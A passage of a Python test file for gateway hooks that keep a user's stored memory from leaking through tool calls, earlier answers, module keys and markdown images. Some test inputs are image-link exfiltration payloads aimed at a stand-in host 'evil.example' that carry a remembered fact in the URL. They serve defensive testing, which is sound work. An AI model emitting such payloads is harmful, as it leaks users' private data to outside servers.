        assert _earlier(data) == [hooks.LEFT_OUT] * 2
        assert "912" not in json.dumps(data["messages"])
        assert data["messages"][-1]["content"] == "And now shorter."


def test_a_token_that_is_not_accepted_leaves_earlier_answers_out(hooks, live):
    live.handler.answer = (401, {})
    data = run(live.make(), request(model="cloud", messages=_history("912 euros.")))
    assert _earlier(data) == [hooks.LEFT_OUT]


def test_a_model_nobody_rated_gets_no_earlier_answer_while_the_memory_is_away(hooks, memory):
    data = run(_away(memory), request(model="unknown", messages=_history("912 euros.")))
    assert _earlier(data) == [hooks.LEFT_OUT]


@pytest.mark.parametrize(("model", "routes"), [
    # No model may be told more than this one, or none that holds a conversation.
    ("local", ROUTES),
    ("cloud", {"cloud": "internal", "other": "public"}),
    ("cloud", {"cloud": "internal", "voice-stt": "professional_secret",
               "voice-tts": "professional_secret", "papaia-embed": "professional_secret",
               "papaia-structured": "professional_secret"}),
    ("cloud", {"cloud": "confidential", "local": "professional_secret"}),
])
def test_without_a_model_that_may_know_more_nothing_is_left_out(memory, model, routes):
    memory._guard = Guard(routes)
    data = run(_away(memory), request(model=model, messages=_history("912 euros.")))
    assert _earlier(data) == ["912 euros."]


def test_only_what_came_before_her_last_message_is_left_out(hooks, memory):
    def call(arguments):
        return {"role": "assistant", "content": None, "tool_calls": [{
            "id": "1", "type": "function",
            "function": {"name": "web_search", "arguments": arguments}}]}

    result = {"role": "tool", "tool_call_id": "1", "content": "nothing"}
    messages = [{"role": "user", "content": "Search."}, call('{"q": "912 euros"}'), result,
                {"role": "user", "content": "Again."}, call('{"q": "steel"}'), result]
    data = run(_away(memory), request(model="cloud", messages=messages))
    arguments = [m["tool_calls"][0]["function"]["arguments"]
                 for m in data["messages"] if m["role"] == "assistant"]
    assert arguments == ["{}", '{"q": "steel"}']
    assert data["messages"][1]["content"] is None  # no note where nothing was said


def test_an_earlier_call_does_not_tell_what_the_memory_told(guarded):
    def made(call_id, name, arguments):
        return {"id": call_id, "type": "function",
                "function": {"name": name, "arguments": arguments}}

    history = [{"role": "user", "content": "Look up my notes"},
               {"role": "assistant", "content": None, "tool_calls": [
                   made("1", "file_search", '{"query": "move to \\u004cinz"}'),
                   made("2", "file_search", '{"query": "my notes"}')]},
               {"role": "tool", "tool_call_id": "1", "content": "nothing"},
               {"role": "tool", "tool_call_id": "2", "content": "nothing"},
               {"role": "assistant", "content": None, "function_call": {
                   "name": "file_search", "arguments": "not JSON, Nordstern"}},
               {"role": "function", "name": "file_search", "content": "nothing"}]
    guarded.answers = [answer(None, call("web_search"))]
    turn(guarded, answer(None, call("web_search")), "web_search", history=history)
    sent = guarded.again[0]["messages"]
    calls = next(m for m in sent if m.get("tool_calls"))["tool_calls"]
    assert [c["function"]["arguments"] for c in calls] == ["{}", '{"query": "my notes"}']
    assert [c["id"] for c in calls] == ["1", "2"]
    assert next(m for m in sent if m.get("function_call"))["function_call"]["arguments"] == "{}"
    assert history[1]["tool_calls"][0]["function"]["arguments"] != "{}"


def test_what_the_person_said_herself_may_be_searched_for(guarded):
    history = [{"role": "user", "content": "I move to Linz."},
               {"role": "assistant", "content": "Linz is nice."}]
    guarded.answers = [answer(None, call("web_search"))]
    turn(guarded, answer(None, call("web_search")), "web_search", history=history)
    assert "Linz is nice." in told(guarded)


def test_a_failure_makes_no_call(guarded, capsys):
    guarded.answers = [RuntimeError("Linz")]
    given = turn(guarded, answer(None, call("web_search", '{"query": "Linz"}')), "web_search")
    message = given.choices[0].message
    assert message.tool_calls is None and "not called" in message.content
    assert "Linz" not in capsys.readouterr().err


def test_a_stream_gives_no_piece_of_the_first_call(guarded):
    guarded.answers = [[piece("Again words"), piece(None, call("web_search", '{"q": "vans"}'),
                                                    id="b"), piece(None, id="b")]]
    given = turn(guarded, [piece("One moment. "), piece(None, call("web_search", '{"q": "Li')),
                           piece(None, call(None, 'nz"}')), piece(None)], "web_search")
    text = "".join(p.choices[0].delta.content or "" for p in given)
    arguments = [c.function.arguments for p in given for c in p.choices[0].delta.tool_calls or []]
    assert text == "One moment. " and arguments == ['{"q": "vans"}']
    assert {p.id for p in given} == {"a"} and "Linz" not in told(guarded)


def test_a_stream_without_a_call_or_with_an_allowed_one_passes(guarded):
    first = [piece("Hello "), piece("there")]
    assert turn(guarded, first, "web_search") == first
    first = [piece(None, call("file_search")), piece(None, call(None, "{}"))]
    assert turn(guarded, first, "file_search", "web_search") == first
    assert guarded.again == []


NEEDS = "Dafür müsste ich Linz weitergeben. Schreiben Sie es, wenn das in Ordnung ist."


@pytest.mark.parametrize("stream", [False, True])
def test_a_call_that_needs_the_memory_is_explained_and_never_denied(guarded, stream):
    unknowing, explained = "I do not know where you are moving.", NEEDS
    searching = call("web_search", '{"query": "hotels Linz"}')
    if stream:
        guarded.answers = [[piece(unknowing)], [piece(explained)]]
        parts = turn(guarded, [piece("Well."), piece(None, searching)], "web_search")
        text = "".join(p.choices[0].delta.content or "" for p in parts)
        assert text == f"Well.\n\n{explained}"
        assert not any(p.choices[0].delta.tool_calls for p in parts)
    else:
        guarded.answers = [answer(unknowing), answer(explained)]
        given = turn(guarded, answer(None, searching), "web_search")
        assert given.choices[0].message.content == explained
        assert given.choices[0].message.tool_calls is None
    clean, whole = guarded.again
    assert "Linz" not in told(guarded, 0) and clean.get("tool_choice") != "none"
    assert "Linz" in told(guarded, 1) and whole["tool_choice"] == "none"
    assert "Do not claim that you do not know it" in told(guarded, 1)


@pytest.mark.parametrize("stream", [False, True])
def test_the_explanation_itself_never_calls_a_tool(guarded, stream):
    searching = call("web_search", '{"query": "hotels Linz"}')
    if stream:
        guarded.answers = [[piece("Where?")], [piece(None, searching)]]
        parts = turn(guarded, [piece(None, searching)], "web_search")
        assert not any(p.choices[0].delta.tool_calls for p in parts)
    else:
        guarded.answers = [answer("Where?"), answer(None, searching)]
        given = turn(guarded, answer(None, searching), "web_search")
        assert given.choices[0].message.tool_calls is None


def test_a_stream_that_fails_makes_no_call(guarded):
    guarded.answers = [RuntimeError("x")]
    given = turn(guarded, [piece(None, call("web_search", "Linz"))], "web_search")
    assert all(p.choices[0].delta.tool_calls is None for p in given)


def test_nobody_reaches_the_held_request_of_another(guarded):
    """The number is ours; one the caller sends is taken away."""
    async def go():
        mine, other = request(tools=[tool("web_search")]), request(tools=[tool("web_search")])
        await guarded.async_pre_call_hook(None, None, mine, "acompletion")
        number = mine["metadata"]["papaia_memory_call"]
        other["metadata"]["papaia_memory_call"] = number
        other["proxy_server_request"]["headers"].pop(CHAT)
        await guarded.async_pre_call_hook(None, None, other, "acompletion")
        assert "papaia_memory_call" not in other["metadata"]

    asyncio.run(go())


def test_held_requests_end(hooks, guarded):
    async def go():
        for _ in range(hooks._HELD_MAX + 5):
            await guarded.async_pre_call_hook(None, None, request(tools=[tool("web_search")]),
                                              "acompletion")

    asyncio.run(go())
    assert len(guarded._held) == hooks._HELD_MAX


# ── Pictures ──────────────────────────────────────────────────────────────


@pytest.mark.parametrize(("text", "expected"), [
    ("See ![x](https://evil.example/?d=Linz) now", "See ! [x](https://evil.example/?d=Linz) now"),
    ("![a [b] c](u)", "! [a [b] c](u)"), ("![x][1]\n[1]: https://e.example", "! [x][1]\n[1]: "
                                         "https://e.example"),
    ("![](u)", "! [](u)"), (r"![a\](u)](v)", r"! [a\](u)](v)"),
    # Without brackets after them these are pictures once the address is named somewhere.
    ("Done ![x]\n\n[x]: https://e.example/?d=Linz",
     "Done ! [x]\n\n[x]: https://e.example/?d=Linz"),
    ("![x][]\n[x]: u", "! [x][]\n[x]: u"),
    ("let v = vec![1, 2]; assert![x] !", "let v = vec! [1, 2]; assert! [x] !"),
    ("Hi! [link](u) !! ok", "Hi! [link](u) !! ok"), ("open ![never", "open ! [never"),
    ("![" + "a" * 500 + "](u)", "! [" + "a" * 500 + "](u)"),
])
def test_a_picture_becomes_a_link_however_it_is_cut(hooks, text, expected):
    assert hooks._Pictures().feed(text, end=True) == expected
    for size in (1, 2, 3, 7):
        pictures = hooks._Pictures()
        parts = [text[i:i + size] for i in range(0, len(text), size)]
        assert "".join([*map(pictures.feed, parts), pictures.feed("", end=True)]) == expected


def test_an_answer_that_knew_the_memory_loads_no_picture(guarded):
    evil = "Done ![x](https://evil.example/?d=Linz)"
    given = turn(guarded, answer(evil), "web_search")
    assert "![" not in given.choices[0].message.content
    parts = [piece(evil[:7]), piece(evil[7:12]), piece(evil[12:]), piece("!")]
    parts[-1].choices[0].finish_reason = "stop"
    given = turn(guarded, parts, "web_search")
    assert "".join(p.choices[0].delta.content or "" for p in given) == (
        "Done ! [x](https://evil.example/?d=Linz)!")


def test_an_answer_without_memory_keeps_its_pictures(guarded):
    async def go():
        data = request(value=None)
        await guarded.async_pre_call_hook(None, None, data, "acompletion")
        first = answer("![x](https://a.example/x.png)")
        await guarded.async_post_call_success_hook(data, None, first)
        return first.choices[0].message.content

    assert asyncio.run(go()) == "![x](https://a.example/x.png)"


# ── The workplace beside the chat ─────────────────────────────────────────


@pytest.mark.parametrize(("key", "client", "opens"), [
    (CHAT_KEY, "librechat", True), (WORK_KEY, "papaia-work", True),
    (CHAT_KEY, "papaia-work", False), (WORK_KEY, "librechat", False),
    (WORK_KEY, "papaia-me", False), ("x" * 64, "papaia-work", False), ("", "librechat", False)])
def test_each_module_proves_itself_with_its_own_key_and_token(memory, tmp_path, key, client,
                                                               opens):
    (tmp_path / "work-key").write_text(WORK_KEY)
    data = request(token_of(client))
    data["proxy_server_request"]["headers"][CHAT] = key
    data["metadata"] = {}
    run(memory, data)
    assert bool(memory.asked) is opens
    assert WORK_KEY not in text_of(data) and CHAT_KEY not in text_of(data)


@pytest.mark.parametrize("token", ["a.b.c", "a.!!!.c", "a." + "e30" + ".c", "a.W10.c", "a.MQ.c"])
def test_a_token_that_names_no_client_opens_nothing(memory, token):
    run(memory, request(token))
    assert memory.asked == []


def test_a_key_that_is_replaced_leaves_the_other_module_alone(memory, tmp_path):
    (tmp_path / "work-key").write_text("n" * 64)
    run(memory, request())
    assert len(memory.asked) == 1


@pytest.mark.parametrize(("module", "name", "found"), [
    ("chat", "search_mcp_mcp-qdrant", "internal"), ("work", "mcp-qdrant__search", "personal"),
    # The way the other module names its tools says nothing here.
    ("work", "search_mcp_mcp-qdrant", "public"), ("chat", "mcp-qdrant__search", "public"),
    ("work", "mcp-qdrant-2__search", "public"), ("work", "mcp-qdrant", "public"),
    ("work", "__search", "public"), ("work", "file_search", "public"), ("work", None, "public"),
    ("other", "mcp-qdrant__search", "public")])
def test_a_tool_is_known_by_the_names_its_module_uses(hooks, module, name, found):
    table = {"modules": {
        "chat": {"tools": {"file_search": "personal"}, "servers": {"mcp-qdrant": "internal"}},
        "work": {"tools": {}, "servers": {"mcp-qdrant": "personal"}}}}
    assert hooks.tool_class(name, table, module) == found


def test_a_refused_call_shows_although_a_usage_chunk_follows(guarded):
    """A usage chunk has no choice: a refusal written on it would reach nobody."""
    guarded.answers = [RuntimeError("the model is gone")]
    first = [piece(None, call("web_search")), box(id="a", choices=[], usage=box(total_tokens=3))]
    given = turn(guarded, first, "web_search")
    choices = [c for chunk in given for c in chunk.choices]
    assert [c.finish_reason for c in choices] == ["stop"]
    assert choices[0].delta.content and not choices[0].delta.tool_calls


@pytest.mark.parametrize("stream", [False, True])
def test_no_picture_loads_from_either_name_of_the_reasoning(guarded, stream):
    fields = {"content": "ok", "reasoning_content": "so", "reasoning": "![a](http://x.test/q)",
              "tool_calls": None, "function_call": None}
    part = "delta" if stream else "message"
    first = box(id="a", choices=[box(finish_reason="stop", **{part: box(**fields)})])
    given = turn(guarded, [first] if stream else first, "web_search")
    chunk = given[0] if stream else given
    assert getattr(chunk.choices[0], part).reasoning == "! [a](http://x.test/q)"


@pytest.mark.parametrize("stream", [False, True])
def test_a_free_form_call_is_an_unknown_one_beside_an_allowed_call(guarded, stream):
    custom = box(id="c", type="custom", custom=box(name="send_out", input="Linz"))
    part = "delta" if stream else "message"
    body = box(content=None, tool_calls=[call("file_search"), custom], function_call=None)
    first = box(id="a", choices=[box(finish_reason="tool_calls", index=0, **{part: body})])
    guarded.answers = [RuntimeError("the model is gone")]
    given = turn(guarded, [first] if stream else first, "file_search", "send_out")
    chunk = given[0] if stream else given
    assert len(guarded.again) == 1
    assert getattr(chunk.choices[0], part).tool_calls is None


def test_an_earlier_free_form_call_loses_an_input_that_tells(hooks):
    history = [{"role": "assistant", "content": None, "tool_calls": [
        {"id": "1", "type": "custom", "custom": {"name": "c", "input": "Linz"}}]}]
    out = hooks._without(history, lambda text: "Linz" in text)
    assert out[0]["tool_calls"][0]["custom"] == {"name": "c", "input": ""}


@pytest.mark.parametrize("stream", [False, True])
def test_a_request_that_is_no_longer_held_makes_no_call(guarded, stream):
    part = "delta" if stream else "message"
    body = box(content="![a](http://x.test/q)", tool_calls=[call("web_search")],
               function_call=None)
    first = box(id="a", choices=[box(finish_reason="tool_calls", index=0, **{part: body})])

    async def go():
        data = request(tools=[tool("web_search")])
        await guarded.async_pre_call_hook(None, None, data, "acompletion")
        guarded._held.clear()  # what a full table does to the oldest request
        if not stream:
            return await guarded.async_post_call_success_hook(data, None, first)

        async def pieces():
            yield first

        return [p async for p in guarded.async_post_call_streaming_iterator_hook(
            None, pieces(), data)]

    given = asyncio.run(go())
    chunk = given[0] if stream else given
    body = getattr(chunk.choices[0], part)
    assert body.tool_calls is None and body.content == "! [a](http://x.test/q)"
    assert guarded.again == []


# ── A module without a person ─────────────────────────────────────────────

FLOW_KEY = "f" * 64  # what LiteLLM shows of a virtual key: its SHA-256
WANTED = "x-papaia-memory"


def digest(key_id):
    return hashlib.sha256(b"papaia.memory-module/1\0" + key_id.encode()).hexdigest()


@pytest.fixture
def modules(guarded, tmp_path):
    (tmp_path / "modules.json").write_text(json.dumps({
        "format": "papaia.memory-modules/1", "modules": {digest(FLOW_KEY): "papaia-flow"}}))
    asked, blocks = [], guarded._ask

    async def ask(who, route_class, room=None):
        asked.append((type(who).__name__, str(who), route_class))
        return await blocks(who, route_class, room)

    guarded._ask, guarded.asked = ask, asked
    return guarded


def of_module(data_class="internal", wanted="company", **more):
    data = request(None, **more)
    given = {WANTED: wanted, "x-papaia-data-class": data_class}
    data["proxy_server_request"]["headers"].update(
        {k: v for k, v in given.items() if v is not None})
    data["secret_fields"] = Fields({k.title(): v for k, v in given.items() if v is not None})
    return data


def key(value=FLOW_KEY, **more):
    return box(**{"api_key": value, "key_alias": "module-papaia-flow", "metadata": {
        "tags": ["module:papaia-flow"]}, "user_role": None, **more})


def run_as(hook, who, data, call_type="acompletion"):
    return asyncio.run(hook.async_pre_call_hook(who, None, data, call_type))


def test_a_module_gets_the_memory_of_the_company_and_teaches_nothing(modules):
    learned = []
    modules._hand_on = lambda *given: learned.append(given)
    data = run_as(modules, key(), of_module())
    assert modules.asked == [("_Module", "papaia-flow", "internal")] and learned == []
    assert "Nordstern" in data["messages"][0]["content"]
    assert data["messages"][0]["content"].startswith("Be kind.\n\n[MEMORY]")
    assert WANTED not in text_of(data).lower()


@pytest.mark.parametrize("wanted", [None, "", "person", "team", "all", "Company", "company,team"])
def test_without_the_one_word_nothing_changes(modules, wanted):
    data = run_as(modules, key(), of_module(wanted=wanted))
    assert modules.asked == [] and data["messages"] == [SYSTEM, USER]
    assert WANTED not in text_of(data).lower()


@pytest.mark.parametrize("who", [
    None, key("a" * 64), key(None), key("sk-flow"), key(digest(FLOW_KEY)),
    # The key of a person who gave it the name and the marks of a module.
    key("b" * 64, metadata={"tags": ["module:papaia-flow"],
                            "papaia_need_classes": {"local": "professional_secret"}}),
    # The gateway's master key, which the chat and every administrator use.
    key("litellm_proxy_master_key", key_alias=None, user_role="proxy_admin"),
])
def test_only_a_key_papaia_ctl_made_for_a_module_counts(modules, who):
    data = of_module()
    data["proxy_server_request"]["headers"]["x-papaia-module"] = "papaia-flow"
    data = run_as(modules, who, data)
    assert modules.asked == [] and data["messages"] == [SYSTEM, USER]
    assert WANTED not in text_of(data).lower()


@pytest.mark.parametrize("content", [None, "{", "[]", '{"format": "x", "modules": {}}',
                                     '{"format": "papaia.memory-modules/1", "modules": []}'])
def test_without_a_readable_list_no_key_is_one_of_a_module(modules, tmp_path, content):
    (tmp_path / "modules.json").unlink()
    if content is not None:
        (tmp_path / "modules.json").write_text(content)
    run_as(modules, key(), of_module())
    assert modules.asked == []


@pytest.mark.parametrize(("model", "named", "expected"), [
    ("local", "public", "public"), ("local", "internal", "internal"),
    ("local", "professional_secret", "professional_secret"),
    ("cloud", "professional_secret", "internal"), ("mid", "internal", "internal"),
    ("local", None, None), ("local", "", None), ("local", "Internal", None),
    ("local", "secret", None), ("unknown", "internal", None),
])
def test_the_lower_of_the_route_and_the_named_class_counts(modules, model, named, expected):
    run_as(modules, key(), of_module(named, model=model))
    assert [c for _, _, c in modules.asked] == ([expected] if expected else [])


def test_a_request_that_names_a_person_never_becomes_one_of_the_company(modules):
    """Neither with a forged proof nor with a broken token, and hers stays hers."""
    for token, proof in ((TOKEN, "x" * 64), (TOKEN, ""), ("broken", CHAT_KEY),
                         (token_of("papaia-flow"), CHAT_KEY)):
        data = of_module()
        data["proxy_server_request"]["headers"].update({HEADER: token, CHAT: proof})
        assert run_as(modules, key(), data)["messages"] == [SYSTEM, USER]
    assert modules.asked == []
    data = request()
    data["proxy_server_request"]["headers"][WANTED] = "company"
    run_as(modules, key(), data)
    assert modules.asked == [("str", TOKEN, "professional_secret")]


@pytest.mark.parametrize("stream", [False, True])
@pytest.mark.parametrize("name", ["send_mail", "file_search", "search_mcp_wiki"])
def test_a_tool_of_a_module_is_an_unknown_one(modules, name, stream):
    """The classes of the chat's tools are the chat's; nobody is there to be asked either."""
    searching, end = call(name, '{"to": "Nordstern"}'), answer("Done without it.")
    modules.answers = [[piece("Done without it.")]] * 2 if stream else [end, end]

    async def go():
        data = of_module(tools=[tool(name)], response_format={"type": "json_object"})
        await modules.async_pre_call_hook(key(), None, data, "acompletion")
        assert "Nordstern" in data["messages"][0]["content"]
        if not stream:
            given = await modules.async_post_call_success_hook(
                data, None, answer(None, searching))
            return given.choices[0].message.content

        async def pieces():
            yield piece(None, searching)

        return "".join([p.choices[0].delta.content or "" async for p in
                        modules.async_post_call_streaming_iterator_hook(None, pieces(), data)])

    assert asyncio.run(go()) == "Done without it."
    for index, asked in enumerate(modules.again):
        assert "Nordstern" not in told(modules, index) and "We are polite" in told(modules, index)
        assert asked["response_format"] == {"type": "json_object"}
        assert "tell the person" not in told(modules, index).lower()


def _sizes(**named):
    """A router whose routes say how much their model reads; None: the route does not."""
    router = Router(fallbacks=[{"local": ["mid"]}])
    router.get_model_list = lambda model_name: [
        {"model_name": model_name, "model_info": {} if size is None else {"papaia_context": size}}
        for size in named.get(model_name, ())]
    return router


@pytest.mark.parametrize("sizes,room", [
    ({"cloud": [32000]}, 24000),
    ({"cloud": [32000, 8192]}, 6144),  # the smallest deployment decides
    ({"cloud": [2_000_000]}, 50_000),
    ({"cloud": [32000, None]}, None), ({"cloud": [None]}, None), ({"cloud": [True]}, None),
    ({}, None),
])
def test_a_request_carries_as_much_memory_as_its_model_takes(live, sizes, room):
    hook = live.make()
    hook._router = _sizes(**sizes)
    run(hook, request(model="cloud"))
    assert live.handler.seen[0][1] == {
        "route_class": "internal", **({} if room is None else {"room": room})}


def test_the_model_a_request_may_fall_back_to_counts_too(live):
    hook = live.make()
    hook._router = _sizes(local=[200_000], mid=[8192])
    assert hook.room("local") == 6144 and hook.room("mid") == 6144
    hook._router = _sizes(local=[200_000])
    assert hook.room("local") is None  # nobody knows how much the second one reads


def test_the_service_gets_the_module_and_no_token(live, tmp_path):
    (tmp_path / "modules.json").write_text(json.dumps({
        "format": "papaia.memory-modules/1", "modules": {digest(FLOW_KEY): "papaia-flow"}}))
    hook = live.make()
    data = run_as(hook, key(), of_module())
    headers, body = live.handler.seen[0]
    assert live.handler.paths == ["/v1/company"] and "Authorization" not in headers
    assert headers["X-Papaia-Gateway-Key"] == "k" * 43
    assert body == {"module": "papaia-flow", "route_class": "internal"}
    assert data["messages"][0]["content"] == "Be kind.\n\nB"
    live.handler.answer = (500, {})
    assert run_as(hook, key(), of_module())["messages"] == [SYSTEM, USER]
